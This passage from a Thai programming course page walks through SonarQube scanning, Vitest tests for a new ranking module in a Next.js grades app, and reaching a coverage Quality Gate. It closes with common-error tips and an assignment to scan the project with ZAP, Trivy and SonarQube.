sonar.javascript.lcov.reportPaths=coverage/lcov.info</pre>
</div>
                        <p><strong>8.4 สแกนครั้งแรก:</strong> SonarQube ใช้ประวัติของ Git (Blame) แยกโค้ดเก่ากับโค้ดใหม่ จึงต้อง <strong>commit ก่อนสแกนทุกครั้ง</strong> ถ้าไม่ commit จะมีคำเตือน <code class="inline-code">Missing blame information</code> จากนั้นสร้าง Coverage แล้วรัน Scanner ผ่าน Docker:</p>
<div class="code-window">
    <div class="code-header">
        <span class="code-lang">PowerShell (โฟลเดอร์ first-nextjs-app)</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre>git add .
git commit -m "test: add vitest unit, component and route handler tests with coverage"
docker compose up -d
docker compose exec app npm run coverage
docker run --rm -e SONAR_HOST_URL=http://host.docker.internal:9000 -e SONAR_TOKEN=$env:SONAR_TOKEN -v "${PWD}:/usr/src" sonarsource/sonar-scanner-cli</pre>
</div>
                        <p>เปิดหน้า Project ใน SonarQube พบ Issue ด้าน Reliability 1 รายการตามรูปที่ 8.6: <code class="inline-code">load()</code> ใน useStudents.ts คืน Promise แต่ไม่ได้รอหรือจัดการ ตรวจโค้ดแล้วพบว่า load มี try...catch ครบ จึงไม่ใช่บั๊กที่เกิดจริงในตอนนี้ แต่ถ้าใครแก้ load ภายหลังแล้วลืม catch จะเกิด Unhandled Rejection ได้ วิธีแก้ที่กฎแนะนำคือเขียน <code class="inline-code">void</code> เพื่อบอกผู้อ่านว่าตั้งใจไม่รอ:</p>
<div class="code-window">
    <div class="code-header">
        <span class="code-lang">hooks/useStudents.ts (diff)</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre>@@ -29,3 +29,3 @@ export function useStudents() {
 
-    load();
+    void load(); // void = ตั้งใจไม่รอ Promise นี้ (load จัดการ Error เองใน try...catch แล้ว)
     return () =&gt; controller.abort();</pre>
</div>
                        <p>commit แล้วสแกนอีกครั้ง Issue เปลี่ยนเป็น Closed (Fixed) และ Quality Gate ผ่าน</p>
                        <p><strong>8.5 โค้ดใหม่ที่ไม่มีเทสต์:</strong> แยกการคำนวณอันดับและค่าเฉลี่ยออกจากหน้ารายละเอียด (หน่วยที่ 7) มาเป็น <code class="inline-code">lib/ranking.ts</code> พร้อมเพิ่มข้อมูล "อยู่ในกลุ่มกี่เปอร์เซ็นต์บน":</p>
<div class="code-window">
    <div class="code-header">
        <span class="code-lang">lib/ranking.ts</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre>import { summarize } from "@/lib/grades";
import type { Student } from "@/types/student";

// ตำแหน่งของนักศึกษาหนึ่งคนเมื่อเทียบกับทั้งห้อง (แยกออกจาก page.tsx เพื่อให้เขียน Unit Test ได้)
export interface Standing {
  rank: number; // อันดับแบบแข่งขัน: คะแนนเท่ากันได้อันดับเดียวกัน เช่น 1, 2, 2, 4
  total: number;
  average: number;
  diff: number; // คะแนนของคนนี้ลบค่าเฉลี่ยของห้อง
  topPercent: number; // อยู่ในกลุ่มบนสุดกี่เปอร์เซ็นต์ของห้อง (ปัดขึ้น)
}

export function standingOf(student: Student, all: Student[]): Standing {
  const total = all.length;
  if (total === 0) {
    return { rank: 1, total: 0, average: student.score, diff: 0, topPercent: 100 };
  }
  const { average } = summarize(all);
  const rank = all.filter((s) =&gt; s.score &gt; student.score).length + 1;
  return {
    rank,
    total,
    average,
    diff: student.score - average,
    topPercent: Math.ceil((rank / total) * 100),
  };
}

// ข้อความเปรียบเทียบกับค่าเฉลี่ย (ต่างกันไม่ถึง 0.05 ถือว่าเท่ากัน เพราะแสดงทศนิยม 1 ตำแหน่ง)
export function describeDiff(diff: number): string {
  if (Math.abs(diff) &lt; 0.05) return "เท่ากับค่าเฉลี่ยพอดี";
  const amount = Math.abs(diff).toFixed(1);
  return diff &gt; 0 ? `สูงกว่าค่าเฉลี่ย ${amount} คะแนน` : `ต่ำกว่าค่าเฉลี่ย ${amount} คะแนน`;
}</pre>
</div>
<div class="code-window">
    <div class="code-header">
        <span class="code-lang">app/students/[id]/page.tsx (diff)</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre>@@ -4,3 +4,4 @@ import { notFound } from "next/navigation";
 import { Suspense } from "react";
-import { getGrade, PASS_SCORE, summarize } from "@/lib/grades";
+import { getGrade, PASS_SCORE } from "@/lib/grades";
+import { describeDiff, standingOf } from "@/lib/ranking";
 import { getCurrentUser } from "@/lib/session";
@@ -34,6 +35,4 @@ export default async function StudentDetailPage({ params }: PageProps&lt;"/students
 
-  const { average } = summarize(all);
-  const rank = all.filter((s) =&gt; s.score &gt; student.score).length + 1;
+  const { rank, total, average, diff, topPercent } = standingOf(student, all);
   const passed = student.score &gt;= PASS_SCORE;
-  const diff = student.score - average;
 
@@ -50,3 +49,3 @@ export default async function StudentDetailPage({ params }: PageProps&lt;"/students
         &lt;Stat label="เกรด" value={getGrade(student.score)} /&gt;
-        &lt;Stat label="อันดับ" value={`${rank} / ${all.length}`} /&gt;
+        &lt;Stat label="อันดับ" value={`${rank} / ${total}`} /&gt;
         &lt;Stat label={`ผ่านเกณฑ์ ${PASS_SCORE}`} value={passed ? "ผ่าน ✅" : "ไม่ผ่าน ❌"} /&gt;
@@ -54,4 +53,3 @@ export default async function StudentDetailPage({ params }: PageProps&lt;"/students
       &lt;p className="mt-6 rounded-lg bg-slate-100 p-4 text-slate-700"&gt;
-        ค่าเฉลี่ยของทั้งห้องคือ {average.toFixed(1)} คะแนน: {student.name}{" "}
-        {diff &gt;= 0 ? `สูงกว่าค่าเฉลี่ย ${diff.toFixed(1)}` : `ต่ำกว่าค่าเฉลี่ย ${Math.abs(diff).toFixed(1)}`} คะแนน
+        ค่าเฉลี่ยของทั้งห้องคือ {average.toFixed(1)} คะแนน: {student.name} {describeDiff(diff)} (อยู่ในกลุ่ม {topPercent}% บนของห้อง)
       &lt;/p&gt;</pre>
</div>
                        <p>commit แล้วสแกน ผลคือ Quality Gate ยัง <strong>ผ่าน</strong> ทั้งที่โค้ดใหม่ไม่มีเทสต์เลย เพราะโค้ดใหม่มีเพียง 12 บรรทัดที่ต้องมีเทสต์ น้อยกว่า 20 บรรทัด (เรื่องที่ 8.9) สำหรับโปรเจกต์ขนาดเล็กให้ปิดการข้ามนี้: หน้า Project → <strong>Project Settings → General Settings → Quality Gate</strong> → ปิด <strong>Ignore duplication and coverage on small changes</strong> → Save แล้วสแกนใหม่:</p>
                        <div class="image-container">
                            <div>
                                <figure class="custom-image-box" style="max-width: 860px;">
                                    <img src="img/unit8-sonar-fail.png" alt="ภาพหน้าจอ SonarQube หน้า Summary ของ first-nextjs-app Quality gate Failed แท็บ New Code มี 1 failed เงื่อนไขที่ไม่ผ่านคือ 0.0% Coverage is less than 80.0% บน 12 New Lines to cover, New issues 0, Duplications 0.0% บน 45 New Lines" class="responsive-img">
                                    <figcaption class="image-caption">
                                        <strong>รูปที่ 8.9:</strong> Quality Gate ไม่ผ่าน: Coverage ของโค้ดใหม่ 0.0% (ต้องอย่างน้อย 80%) บน 12 บรรทัดใหม่ที่ต้องมีเทสต์
                                        <span class="image-source">🔗 แหล่งอ้างอิงภาพ: ภาพหน้าจอจากการรันโค้ดตัวอย่างจริง</span>
                                    </figcaption>
                                </figure>
                            </div>
                        </div>
                        <p>ถ้าเพิ่ม <code class="inline-code">-Dsonar.qualitygate.wait=true</code> ต่อท้ายคำสั่ง Scanner จะรอผล Quality Gate และคืน Exit Code ที่ไม่ใช่ 0 เมื่อไม่ผ่าน ซึ่งใช้หยุด CI ได้:</p>
<div class="code-window">
    <div class="code-header">
        <span class="code-lang">Output</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre># สแกนอีกครั้งหลัง commit โค้ดใหม่ที่ยังไม่มีเทสต์ (Quality Gate ไม่ผ่าน)
PS&gt; docker run --rm -e SONAR_HOST_URL=http://host.docker.internal:9000 -e SONAR_TOKEN=$env:SONAR_TOKEN -v "${PWD}:/usr/src" sonarsource/sonar-scanner-cli -Dsonar.qualitygate.wait=true
...
08:18:40.914 ERROR QUALITY GATE STATUS: FAILED - View details on http://host.docker.internal:9000/dashboard?id=first-nextjs-app
08:18:40.950 INFO  EXECUTION FAILURE
PS&gt; $LASTEXITCODE
3</pre>
</div>
                        <p><strong>8.6</strong> เขียนเทสต์ให้โค้ดใหม่ ครอบคลุมอันดับที่คะแนนเท่ากัน ห้องว่าง และค่าที่ใกล้ศูนย์:</p>
<div class="code-window">
    <div class="code-header">
        <span class="code-lang">tests/unit/ranking.test.ts</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre>import { describe, expect, it } from "vitest";
import { describeDiff, standingOf } from "@/lib/ranking";
import type { Student } from "@/types/student";

const s = (id: number, score: number): Student =&gt; ({ id, name: `นักศึกษา ${id}`, score });
const room = [s(1, 90), s(2, 80), s(3, 80), s(4, 50)]; // ค่าเฉลี่ย 75

describe("standingOf", () =&gt; {
  it("คำนวณอันดับ ค่าเฉลี่ย และผลต่าง", () =&gt; {
    expect(standingOf(room[0], room)).toEqual({ rank: 1, total: 4, average: 75, diff: 15, topPercent: 25 });
  });

  it("คะแนนเท่ากันได้อันดับเดียวกัน และอันดับถัดไปข้ามไป", () =&gt; {
    expect(standingOf(room[1], room).rank).toBe(2);
    expect(standingOf(room[2], room).rank).toBe(2);
    expect(standingOf(room[3], room).rank).toBe(4);
  });

  it("ห้องว่างไม่หารด้วยศูนย์", () =&gt; {
    expect(standingOf(s(9, 60), [])).toEqual({ rank: 1, total: 0, average: 60, diff: 0, topPercent: 100 });
  });
});

describe("describeDiff", () =&gt; {
  it.each([
    [15, "สูงกว่าค่าเฉลี่ย 15.0 คะแนน"],
    [-25, "ต่ำกว่าค่าเฉลี่ย 25.0 คะแนน"],
    [0.04, "เท่ากับค่าเฉลี่ยพอดี"],
    [-0.04, "เท่ากับค่าเฉลี่ยพอดี"],
  ])("ผลต่าง %d → %s", (diff, text) =&gt; {
    expect(describeDiff(diff)).toBe(text);
  });
});</pre>
</div>
                        <p>commit, สร้าง Coverage และสแกนใหม่:</p>
<div class="code-window">
    <div class="code-header">
        <span class="code-lang">Output</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre>PS&gt; docker run --rm -e SONAR_HOST_URL=http://host.docker.internal:9000 -e SONAR_TOKEN=$env:SONAR_TOKEN -v "${PWD}:/usr/src" sonarsource/sonar-scanner-cli -Dsonar.qualitygate.wait=true
08:15:53.430 INFO  SonarScanner CLI 8.5.0.16571
08:16:24.404 INFO  Project key: first-nextjs-app
08:16:45.339 INFO  52 files indexed (done)
08:16:46.402 INFO  Analysing [/usr/src/coverage/lcov.info]
08:17:23.682 INFO  QUALITY GATE STATUS: PASSED - View details on http://host.docker.internal:9000/dashboard?id=first-nextjs-app
08:17:23.983 INFO  EXECUTION SUCCESS
PS&gt; $LASTEXITCODE
0</pre>
</div>
                        <div class="image-container">
                            <div>
                                <figure class="custom-image-box" style="max-width: 860px;">
                                    <img src="img/unit8-sonar-pass.png" alt="ภาพหน้าจอ SonarQube Quality gate Passed แท็บ New Code: New issues 0, Accepted issues 0, Coverage 83.3% Required at least 80.0% บน 12 New Lines to cover, Duplications 0.0% บน 79 New Lines และ Security Hotspots 0" class="responsive-img">
                                    <figcaption class="image-caption">
                                        <strong>รูปที่ 8.10:</strong> Quality Gate ผ่าน: Coverage ของโค้ดใหม่ 83.3% (บรรทัดที่เหลืออยู่ใน page.tsx ซึ่งเป็น Server Component)
                                        <span class="image-source">🔗 แหล่งอ้างอิงภาพ: ภาพหน้าจอจากการรันโค้ดตัวอย่างจริง</span>
                                    </figcaption>
                                </figure>
                            </div>
                        </div>
                    </div>
                </div>

                <div class="step-box">
                    <div class="step-num">ขั้นตอนที่ 9</div>
                    <div class="step-detail">
                        <strong>อัปเดตความก้าวหน้า ตรวจคุณภาพทั้งหมด และส่งงาน</strong>
                        <p><strong>9.1</strong> แก้ <code class="inline-code">data/milestones.ts</code> หน่วยที่ 7 เป็น "done" และเพิ่มหน่วยที่ 8 (ยังไม่มีหน้าให้ลิงก์ จึงไม่ใส่ link):</p>
<div class="code-window">
    <div class="code-header">
        <span class="code-lang">data/milestones.ts (เฉพาะหน่วยที่ 7–8)</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre>  {
    unit: 7,
    title: "เว็บแอปพลิเคชันฟูลสแตกด้วย Next.js",
    skills: ["Dynamic Routing", "Route Handlers", "Server Actions", "Cache + Cookie"],
    status: "done",
    link: { href: "/students/1", label: "หน้ารายละเอียดนักศึกษา" },
  },
  {
    unit: 8,
    title: "ทดสอบ ตรวจคุณภาพ และตรวจความปลอดภัย",
    skills: ["Vitest + Testing Library", "Core Web Vitals", "OWASP ZAP", "Trivy", "SonarQube"],
    status: "in-progress",
  },
];</pre>
</div>
                        <p><strong>9.2</strong> ตรวจทุกด่านในคำสั่งเดียว (ด่านใดไม่ผ่านจะหยุดทันทีเพราะใช้ <code class="inline-code">&amp;&amp;</code>) ผลจริงของ Coverage ส่วน lib:</p>
<div class="code-window">
    <div class="code-header">
        <span class="code-lang">PowerShell</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre>docker compose exec app sh -c "npx tsc --noEmit &amp;&amp; npm run lint &amp;&amp; npm run coverage &amp;&amp; npm run build"</pre>
</div>
<div class="code-window">
    <div class="code-header">
        <span class="code-lang">Output (ตัดเฉพาะผลเทสต์และ Coverage ของ lib)</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre>PS&gt; docker compose exec app npm run coverage
...
 Test Files  6 passed (6)
      Tests  34 passed (34)
   Start at  08:13:50
   Duration  8.48s (environment 80%, import 7%, transform 7%, worker 4%, tests 2%)

 % Coverage report from v8
-------------------|---------|----------|---------|---------|-------------------
File               | % Stmts | % Branch | % Funcs | % Lines | Uncovered Line #s 
-------------------|---------|----------|---------|---------|-------------------
 lib               |   43.15 |    42.64 |   54.54 |   41.25 |                   
  api.ts           |       0 |        0 |       0 |       0 | 10-48             
  auth-cookie.ts   |       0 |      100 |     100 |       0 | 2-4               
  grades.ts        |     100 |      100 |     100 |     100 |                   
  progress.ts      |       0 |        0 |       0 |       0 | 4-7               
  ranking.ts       |     100 |      100 |     100 |     100 |                   
  score-api.ts     |       0 |        0 |       0 |       0 | 5-9               
  session.ts       |       0 |        0 |       0 |       0 | 10-22             
  students.ts      |       0 |        0 |       0 |       0 | 12-26             
  ...ntsReducer.ts |   66.66 |       50 |     100 |    62.5 | 25,29,35          
  validation.ts    |     100 |    83.33 |     100 |     100 | 9,14              
-------------------|---------|----------|---------|---------|-------------------</pre>
</div>
                        <div class="error-alert-box">
                            <span class="error-title">⚠️ ข้อผิดพลาดที่พบบ่อยในหน่วยนี้และวิธีแก้</span>
                            <ul style="margin: 10px 0 0 20px; overflow-wrap: anywhere;">
                                <li><strong>เทสต์ที่ใช้ Mock โยน Error ล้มทั้งที่โค้ดถูก</strong> — <code>beforeEach(() =&gt; mock.mockReset())</code> คืนค่า Mock ออกไป Vitest จึงเรียกเป็นฟังก์ชันเก็บกวาด ให้ใส่ปีกกา <code>beforeEach(() =&gt; { mock.mockReset(); })</code></li>
                                <li><strong><code>Failed to parse file ... Excluding it from coverage</code></strong> — ไฟล์ที่ <code>import "server-only"</code> แต่ยังไม่ได้ติดตั้งแพ็กเกจ server-only ให้รัน <code>npm install server-only</code></li>
                                <li><strong><code>Found multiple elements with the label text</code> หรือเทสต์ที่สองเห็นปุ่มของเทสต์แรก</strong> — ลืม <code>afterEach(cleanup)</code> เมื่อไม่ได้เปิด globals ของ Vitest</li>
                                <li><strong><code>Cannot find package '@/lib/...'</code> ในเทสต์</strong> — ไม่ได้ตั้ง <code>resolve.tsconfigPaths: true</code> ใน vitest.config.mts</li>
                                <li><strong>ESLint เตือน <code>Unused eslint-disable directive</code> ในโฟลเดอร์ coverage</strong> — เพิ่ม <code>"coverage/**"</code> ใน globalIgnores</li>
                                <li><strong>Lighthouse ได้คะแนน Performance ต่ำผิดปกติ</strong> — วัดในโหมดพัฒนา หรือมีส่วนขยายของเบราว์เซอร์ ต้องใช้ Production Build ในหน้าต่าง InPrivate</li>
                                <li><strong>หลังเพิ่ม CSP หน้าเว็บโหมดพัฒนาขึ้น Error เรื่อง <code>unsafe-eval</code></strong> — โหมดพัฒนาต้องมี <code>'unsafe-eval'</code> (โค้ดในขั้นตอนที่ 6 ใส่ให้เฉพาะ NODE_ENV=development แล้ว)</li>
                                <li><strong>ZAP รายงาน <code>Total of 0 URLs</code> หรือเชื่อมต่อไม่ได้</strong> — ใช้ <code>localhost</code> ซึ่งภายในคอนเทนเนอร์หมายถึงตัวคอนเทนเนอร์เอง ต้องใช้ <code>host.docker.internal</code> และเซิร์ฟเวอร์ต้องเปิดอยู่</li>
                                <li><strong>ZAP สแกนเสร็จแต่ไม่มีไฟล์รายงาน</strong> — ไม่ได้ Mount โฟลเดอร์ไปที่ <code>/zap/wrk</code> หรือลืม <code>:rw</code></li>
                                <li><strong>rules.tsv ไม่มีผล</strong> — คั่นช่องด้วยช่องว่างแทน Tab หรือไม่ได้คัดลอกไฟล์ไปไว้ในโฟลเดอร์ที่ Mount</li>
                                <li><strong>Trivy สแกนช้ามาก</strong> — ครั้งแรกต้องดาวน์โหลดฐานข้อมูล ใช้ Volume <code>trivy-cache</code> และข้าม node_modules ด้วย <code>--skip-dirs</code></li>
                                <li><strong>SonarScanner แจ้ง <code>Not authorized</code> หรือ <code>401</code></strong> — ตัวแปร <code>$env:SONAR_TOKEN</code> ว่าง (เปิดหน้าต่าง PowerShell ใหม่แล้วค่าหาย) หรือ Token หมดอายุ</li>
                                <li><strong>Quality Gate ผ่านทั้งที่โค้ดใหม่ไม่มีเทสต์</strong> — โค้ดใหม่น้อยกว่า 20 บรรทัด หรือยังไม่ได้ commit ก่อนสแกน (ไม่มี Blame จึงแยกโค้ดใหม่ไม่ได้)</li>
                                <li><strong>คอนเทนเนอร์ SonarQube หยุดเองหลังเริ่มไม่นาน</strong> — หน่วยความจำของ Docker Desktop ไม่พอ ปิดโปรแกรมอื่นหรือเพิ่ม Memory ใน Settings → Resources (บน Linux ต้องตั้ง <code>vm.max_map_count</code>)</li>
                            </ul>
                        </div>
                        <p><strong>9.3 ส่งงาน:</strong> ให้ทั้งสองโปรเจกต์ผ่านการตรวจแล้ว จึง Merge และ Push:</p>
<div class="code-window">
    <div class="code-header">
        <span class="code-lang">PowerShell</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre># first-nextjs-app
git add .
git status
git commit -m "fix: add security headers, reserve layout space and cover ranking"
git switch main
git merge feature/quality
git branch -d feature/quality
git push

# score-api
cd ../score-api
git add src/server.js
git commit -m "fix: hide x-powered-by and send nosniff header"
git switch main
git merge feature/security-headers
git push</pre>
</div>
                        <p style="font-size:0.9rem; color:#64748b;">💡 ตรวจ <code class="inline-code">git status</code> ว่าไม่มีโฟลเดอร์ <code class="inline-code">coverage/</code>, <code class="inline-code">zap/</code> (รายงาน) หรือ <code class="inline-code">.scannerwork/</code> ถ้ามี zap/ ให้เพิ่มใน .gitignore ส่วน <code class="inline-code">.zap/rules.tsv</code> ต้อง commit เมื่อเลิกใช้ให้หยุด SonarQube ด้วย <code class="inline-code">docker stop sonarqube</code> (ข้อมูลยังอยู่ใน Volume เปิดใหม่ด้วย <code class="inline-code">docker start sonarqube</code>)</p>
                    </div>
                </div>
            </section>

            <hr style="margin: 40px 0; border: 0; border-top: 1px dashed #cbd5e1;">

            <section class="assignment-box">
                <h3>📝 5. งานที่มอบหมายและเกณฑ์การประเมินผล (Assignment)</h3>
                <p><strong>ใบงานที่ 8: เพิ่มเทสต์ให้ครอบคลุม และจัดทำรายงานผลการตรวจสอบคุณภาพและความปลอดภัย</strong></p>
                <br>
                <p><strong>คำสั่ง:</strong> ทำงานบน Branch ใหม่ชื่อ <code class="inline-code">feature/assignment-8</code> ในโปรเจกต์ first-nextjs-app (และ score-api ถ้ามีการแก้ไข) แล้ว:</p>
                <ul style="margin-left: 20px;">
                    <li>เขียนเทสต์ให้ <code class="inline-code">lib/api.ts</code> (ใช้ <code class="inline-code">vi.stubGlobal("fetch", vi.fn())</code> จำลองกรณีสำเร็จ, 4xx ที่มีข้อความจาก API และเชื่อมต่อไม่ได้) และ Component Test อย่างน้อย 2 คอมโพเนนต์ เช่น StudentRow (ปุ่มลบแสดงเฉพาะเมื่อมี onDelete) และ Toolbar (พิมพ์ค้นหาแล้ว onQueryChange ถูกเรียก) ให้ Coverage ของโฟลเดอร์ lib อย่างน้อย 70%</li>
                    <li>ถ้าทำใบงานที่ 7 แล้ว ให้เขียนเทสต์ Route Handler <code class="inline-code">/api/students/stats</code> ทั้งกรณีปกติและ 400 (ถ้ายังไม่ได้ทำ ให้เขียนเทสต์ Route Handler <code class="inline-code">/api/students</code> ที่รองรับ <code class="inline-code">?q=</code> แทน)</li>
                    <li>วัด Lighthouse ของหน้า <code class="inline-code">/students</code> และ <code class="inline-code">/students/1</code> บน Production Build ให้หมวด Accessibility และ Best Practices ได้อย่างน้อย 90 ถ้าไม่ถึงให้แก้ตามคำแนะนำอย่างน้อย 1 รายการ แล้ววัดซ้ำ</li>
                    <li>สแกน ZAP (เว็บและ Score API), Trivy (ทั้งสองโปรเจกต์ และ Image ที่ใช้ทั้งหมด) และ SonarQube ให้ Quality Gate ผ่าน โดยปิด "Ignore duplication and coverage on small changes" ไว้</li>
                    <li>เขียนไฟล์ <code class="inline-code">SECURITY-REPORT.md</code> ที่โฟลเดอร์หลัก มีตารางสรุปผลของแต่ละเครื่องมือ (ก่อน/หลัง), รายการที่แก้ และรายการที่ยอมรับความเสี่ยงหรือเป็น False Positive พร้อมเหตุผล Merge เข้า <code class="inline-code">main</code> และ Push ส่งลิงก์ Repository พร้อมภาพหน้าจอ: (1) ผล <code class="inline-code">vitest run --coverage</code> (2) Lighthouse ทั้ง 2 หน้า (3) ผลสรุปของ ZAP (4) ผลของ Trivy (5) หน้า Summary ของ SonarQube ที่ Passed</li>
                </ul>
                <br>
                <p><strong>📊 เกณฑ์การตัดคะแนน (คะแนนเต็ม 5 คะแนน):</strong></p>
                <ul style="margin-left: 20px; font-size: 0.9rem; color: #78350f;">
                    <li>• เทสต์ของ lib/api.ts และ Route Handler ครอบคลุมกรณีสำเร็จและผิดพลาด ใช้ Mock อย่างถูกต้อง และ Coverage ของ lib ถึง 70% (1 คะแนน)</li>
                    <li>• Component Test ค้นหาด้วย Role หรือ Label ตามแนวทางของ Testing Library ตรวจพฤติกรรมที่ผู้ใช้เห็น ไม่ใช่ State ภายใน (1 คะแนน)</li>
                    <li>• Lighthouse ได้ตามเกณฑ์ และแสดงผลก่อน/หลังของสิ่งที่แก้ (1 คะแนน)</li>
                    <li>• สแกนด้วย ZAP, Trivy และ SonarQube ครบ Quality Gate ผ่าน และ SECURITY-REPORT.md ระบุการตัดสินใจพร้อมเหตุผลที่ถูกต้อง (1 คะแนน)</li>
                    <li>• tsc, lint, เทสต์ทั้งหมด และ Build ผ่าน ไม่มี Token หรือรายงานที่สร้างอัตโนมัติถูก commit ทำงานบน Branch, Commit ที่สื่อความหมาย, Merge และ Push ครบ (1 คะแนน)</li>
                </ul>
            </section>

        </div>
    </div>

    <script src="../assets/js/script.js?v=<?php echo filemtime(__DIR__ . "/../assets/js/script.js"); ?>"></script>
    <script src="../assets/js/lightbox.js?v=<?php echo filemtime(__DIR__ . "/../assets/js/lightbox.js"); ?>"></script>
    <script src="../assets/js/ts-runner.js?v=<?php echo filemtime(__DIR__ . "/../assets/js/ts-runner.js"); ?>"></script>
</body>

</html>
